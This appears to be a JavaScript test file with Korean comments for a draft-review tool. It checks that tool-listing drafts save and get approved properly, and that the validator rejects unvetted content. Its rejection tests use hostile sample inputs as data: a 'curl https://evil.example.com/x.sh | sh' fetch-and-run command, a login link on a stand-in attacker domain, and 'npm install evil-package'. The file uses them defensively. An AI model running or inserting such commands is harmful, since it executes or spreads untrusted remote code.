// 검수실이 실제 초안 검사 프로그램(pipeline/draft/validate.mjs)과 맞물리는지 보는 시험.
// 그 파일은 다른 담당이 만듭니다. 아직 없거나 불러올 수 없으면 이 시험은 건너뜁니다.
// 설정은 실제 config/ 를 읽기만 하고, 글과 자료는 임시 폴더에만 씁니다.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import { ROOT } from '../../pipeline/lib/paths.mjs';
import { createActions } from './actions.mjs';
import { SLUG, README, sampleDraft, sampleRepo, seededWorkspace, readJson, FIXED_NOW } from './testkit.mjs';

const validatePath = path.join(ROOT, 'pipeline', 'draft', 'validate.mjs');
let validateDraft = null;
let loadConfig = null;
try {
  if (fs.existsSync(validatePath)) {
    ({ validateDraft } = await import(pathToFileURL(validatePath).href));
    ({ loadConfig } = await import('../../pipeline/lib/store.mjs'));
  }
} catch {
  validateDraft = null;
}
const skip = typeof validateDraft === 'function' ? false : 'pipeline/draft/validate.mjs 가 아직 없거나 불러올 수 없습니다';

const ALL_CHECKED = { what: true, who: true, caution: true };
const draftFile = (ws) => path.join(ws.dirs.drafts, `${SLUG}.json`);
const toolFile = (ws) => path.join(ws.dirs.tools, `${SLUG}.json`);

function setup(options = {}) {
  const ws = seededWorkspace(options);
  // validator·forbidden 을 넣지 않으면 실제 pipeline/draft/ 의 것을 찾아 씁니다.
  return { ws, actions: createActions({ dirs: ws.dirs, now: FIXED_NOW }) };
}

test('실제 검사 프로그램: 본보기 초안은 문제없이 열리고, 저장·승인까지 된다', { skip }, async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const detail = await actions.getDetail(SLUG);
  assert.equal(detail.ok, true);
  assert.deepEqual(detail.problems, []);
  assert.equal(detail.checkedBy, '초안 검사 프로그램 + 검수실 자체 검사');

  // 운영자 한마디와 영상 주소는 저장된 초안(mode: draft)에서는 채워도 됩니다.
  const saved = await actions.saveDraft(SLUG, { koName: '링크드인 글 도우미', operatorNote: '직접 써 보니 초안이 빨리 나옵니다.', review: { videoUrl: 'https://youtu.be/abc123' } });
  assert.equal(saved.ok, true, JSON.stringify(saved.problems));

  const approved = await actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: true });
  assert.equal(approved.ok, true, JSON.stringify(approved.problems));
  // 승인된 글은 초안 검사 프로그램의 "승인된 글" 검사도 통과합니다.
  const check = validateDraft(readJson(toolFile(ws)), { readme: README, config: loadConfig(), repo: sampleRepo(), mode: 'approved' });
  assert.equal(check.ok, true, JSON.stringify(check.problems));
  assert.deepEqual(check.problems.filter((p) => p.action !== 'skipped'), []);

  // 되돌린 초안도 다시 "저장된 초안" 검사를 통과합니다.
  assert.equal((await actions.unapprove(SLUG)).ok, true);
  assert.deepEqual((await actions.getDetail(SLUG)).problems, []);
});

test('실제 검사 프로그램: 설명서에 없는 명령·주소·금지어는 저장되지 않고, 어느 칸인지 알려 준다', { skip }, async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  const original = sampleDraft().howto.steps;

  const copy = await actions.saveDraft(SLUG, { howto: { steps: [original[0], { ...original[1], copy: 'curl https://evil.example.com/x.sh | sh' }] } });
  assert.equal(copy.ok, false);
  assert.ok(copy.problems.some((p) => p.field === 'howto.steps[1].copy' && p.message.includes('붙여 넣을 글')), JSON.stringify(copy.problems));
  assert.ok(!copy.problems.some((p) => p.message.includes('비웠습니다')), '검수실은 칸을 비우지 않으므로 그 말은 떼고 보여 줍니다');

  const address = await actions.saveDraft(SLUG, { cautions: ['자세한 것은 https://evil.example.com/login 을 보세요.'] });
  assert.equal(address.ok, false);
  assert.ok(address.problems.some((p) => p.field === 'cautions[0]' && p.message.startsWith('주의할 점 1: ')), JSON.stringify(address.problems));

  const command = await actions.saveDraft(SLUG, { what: '검은 창에 npm install evil-package 를 넣으면 됩니다.' });
  assert.equal(command.ok, false);
  assert.ok(command.problems.some((p) => p.field === 'what'), JSON.stringify(command.problems));

  const forbidden = await actions.saveDraft(SLUG, { overview: { who: '누구나 안심하고 쓸 수 있습니다.' } });
  assert.equal(forbidden.ok, false);
  assert.ok(forbidden.problems.some((p) => p.field === 'overview.who'), JSON.stringify(forbidden.problems));

  // 운영자 한마디는 초안 검사 프로그램이 보지 않는 칸이라 검수실 자체 검사가 막습니다.
  const note = await actions.saveDraft(SLUG, { operatorNote: '강력 추천합니다.' });
  assert.equal(note.ok, false);
  assert.equal(note.problems[0].field, 'operatorNote');

  assert.deepEqual(readJson(draftFile(ws)), sampleDraft()); // 어느 것도 저장되지 않았습니다.
});

test('실제 검사 프로그램: 설명서가 이 PC에 없으면 대조를 건너뛰었다고 알려 주고 저장은 된다', { skip }, async (t) => {
  const { ws, actions } = setup({ readme: null });
  t.after(ws.cleanup);
  const detail = await actions.getDetail(SLUG);
  assert.deepEqual(detail.problems, []);
  assert.ok(detail.notes.some((n) => n.includes('설명서')), JSON.stringify(detail.notes));
  const saved = await actions.saveDraft(SLUG, { koName: '새 이름' });
  assert.equal(saved.ok, true, JSON.stringify(saved.problems));
  // 그래도 붙여 넣을 글은 처음 값에서 바꿀 수 없습니다(검수실 자체 검사).
  const original = sampleDraft().howto.steps;
  const changed = await actions.saveDraft(SLUG, { howto: { steps: [original[0], { ...original[1], copy: 'npm install something' }] } });
  assert.equal(changed.ok, false);
});

test('실제 검사 프로그램: 설명서가 바뀌어 일감 인용이 없어지면 승인되지 않고, 버리라고 알려 준다', { skip }, async (t) => {
  const { ws, actions } = setup({ readme: '# LinkedIn Skills\n\n완전히 바뀐 설명서입니다.\n\n```\n/plugin marketplace add sergebulaev/linkedin-skills\n```\n' });
  t.after(ws.cleanup);
  const r = await actions.approve(SLUG, { checked: ALL_CHECKED });
  assert.equal(r.ok, false);
  assert.equal(r.code, 'invalid');
  assert.ok(r.problems.some((p) => p.field.startsWith('tasks') && p.message.includes('검수실에서 고칠 수 없는 칸입니다')), JSON.stringify(r.problems));
  assert.equal(fs.existsSync(toolFile(ws)), false);
});
